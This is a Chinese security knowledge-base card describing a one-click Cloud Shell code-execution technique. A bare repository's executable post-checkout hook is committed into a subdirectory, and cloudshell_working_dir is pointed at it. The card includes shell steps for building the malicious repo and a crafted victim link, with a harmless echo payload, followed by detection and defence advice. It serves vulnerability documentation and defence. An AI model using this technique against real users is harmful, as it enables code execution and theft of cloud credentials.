---
id: cloud-cloudshell-working-dir-bare-repo-hooks-checkout-rce
title: 云 Shell 一键链接 cloudshell_working_dir 指向仓库内嵌裸仓库：cloudshell_open 的 git checkout 执行 hooks 脚本导致代码执行
type: scenario
domain: cloud
path: cloud
technique: cloudshell-working-dir-bare-repo-hooks-checkout-rce
tags:
- cloud
- cloud-shell
- git
- hooks
- bare-repository
- rce
- one-click
- supply-chain
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1235
  verified_at: '2026-12-14T08:33:33+08:00'
  notes: 已对照原文与13张图片核对；cloudshell_open克隆/cd working_dir/git checkout、裸仓库hooks入库、checkout触发钩子输出均与原文一致；已修正pre-checkout表述
url: /docs/cloud/cloud-cloudshell-working-dir-bare-repo-hooks-checkout-rce/
draft: false
kb_aliases:
- cloudshell_working_dir
- 裸仓库 hooks 执行
- bare repository hooks
- git checkout 钩子 RCE
- Cloud Shell 一键链接 RCE
---

## 一句话结论

云 Shell 的 `cloudshell_open` 会按 URL 参数 `cloudshell_git_repo` 克隆仓库、`cd "$cloudshell_working_dir"` 进入指定子目录、再 `git checkout "$cloudshell_git_branch"`；攻击者把裸仓库布局（`hooks/`、`HEAD`、`refs/`、`objects/` 等，没有 `.git/`）作为普通文件放进仓库的一个子目录，并把 `cloudshell_working_dir` 指向它，受害者点一次链接，`git checkout` 就会把该目录当作仓库根并执行其中的客户端钩子（如 `hooks/post-checkout`），实现一键代码执行。

## 原理

- **一键参数直接进入 git 命令**：`cloudshell_open` 的代码逻辑为 `git clone -- "$cloudshell_git_repo" "$target_directory"`、`cd "$cloudshell_working_dir"`、`git checkout "$cloudshell_git_branch"`。三个参数均来自 URL，虽然做了常规过滤，但攻击者仍能完全控制克隆内容、进入的子目录和分支名。
- **普通仓库里的钩子会被 git 忽略**：客户端钩子默认放在 `.git/hooks/`，而 `.git/` 不会被提交，因此常规仓库无法携带钩子。
- **裸仓库布局可以提交**：`git init --bare` 生成的是平面布局，`hooks/` 位于仓库根目录，没有 `.git/` 子目录。把这样一个裸仓库放进普通仓库的子目录后，`hooks/` 会作为普通文件被提交并保留可执行位。
- **checkout 时钩子被触发**：`cloudshell_open` 先 `cd` 进该子目录再执行 `git checkout`；git 在该目录发现 `HEAD`/`objects`/`refs`，把它当作仓库根，checkout 后按钩子名执行 `hooks/post-checkout` 等脚本。脚本由受害者用户权限执行，位于其已登录的 Cloud Shell 容器内，继承云凭据。
- 原文 PoC 在 checkout 时成功打印了钩子中的标记内容，平台已修复。

## 触发条件

- 目标云 Shell 提供 `cloudshell_git_repo`/`cloudshell_working_dir`/`cloudshell_git_branch` 一类一键打开仓库的 URL 参数或 CLI（`cloudshell_open`）。
- `cloudshell_working_dir` 可指向克隆目录内的任意子目录（无白名单）。
- 攻击者能托管公开仓库，并在子目录中提交带可执行钩子的裸仓库布局。
- 受害者点击链接（或执行相应 `cloudshell_open` 命令）。

## 利用步骤

1. 创建普通仓库 `poc`，在其中创建子目录 `evilgitdirectory`。
2. 在子目录内 `git init --bare` 生成裸仓库布局，写入钩子并置可执行：

```sh
mkdir -p poc/evilgitdirectory && cd poc
git init && echo readme > README.md
cd evilgitdirectory && git init --bare .
cat > hooks/post-checkout <<'EOF'
#!/bin/sh
echo "arbitrary evil code goes here ;)"
EOF
chmod +x hooks/post-checkout
cd ../..
```

3. 在外层仓库提交并推送（裸仓库布局没有 `.git/`，`hooks/` 会作为普通文件入库）：

```sh
git add -A && git commit -m "add bare repo" && git push
```

4. 构造链接诱导受害者打开：

```text
https://ssh.cloud.google.com/console/editor?cloudshell_git_repo=https://github.com/<attacker>/poc&cloudshell_git_branch=master&cloudshell_working_dir=evilgitdirectory
```

5. 受害者点击后，`cloudshell_open` 克隆、`cd evilgitdirectory`、`git checkout master`，`hooks/post-checkout` 执行；终端出现钩子输出（原文为 `arbitrary evil code goes here ;)`）。

## PoC

最小钩子与链接如上；核心是把裸仓库的 `hooks/post-checkout` 提交为普通文件，并让 `cloudshell_working_dir` 指向该裸仓库目录。原文实测 checkout 时钩子内容被打印。

## 变体与关联

- 服务端裸仓库钩子变体（Git 服务/Git 节点把数据目录识别为裸仓库执行 `hooks/pre-push`），见 [[web-nodejs-n8n-git-node-bare-repo-hook-rce]]；本卡是客户端 `git checkout` 触发，投递方式为云 IDE 一键链接。
- 克隆期钩子变体：子模块符号链接使 `.git` 被改写后在 clone 阶段执行钩子（CVE-2024-32002 一类）。
- 同一 `cloudshell_open` 的其他参数面：`cloudshell_git_repo` + `open_in_editor` 触发语言服务器导入执行（见同目录云 Shell 语言服务器卡）、`cloudshell_go_get_repo` 触发 go get 链。
- 边界：平台若禁止 `cloudshell_working_dir` 指向含 git 元数据的子目录、或在 clone 后清除钩子/限制执行位，本链不成立。

## 检测与防御

- **平台侧**：`cloudshell_working_dir` 限制为普通工作目录（拒绝含 `HEAD`/`objects`/`hooks` 的目录）；克隆后移除可执行位与 `hooks/` 内容；一键链接打开前弹窗确认目标仓库。
- **用户侧**：不要点击来源不明的 Cloud Shell 一键链接；在 Cloud Shell 内避免对不可信仓库执行 `git checkout`。
- **检测**：一键链接参数中出现指向子目录的 `cloudshell_working_dir`；Cloud Shell 内出现裸仓库布局的 checkout、`hooks/*` 脚本执行、异常子进程与外联。
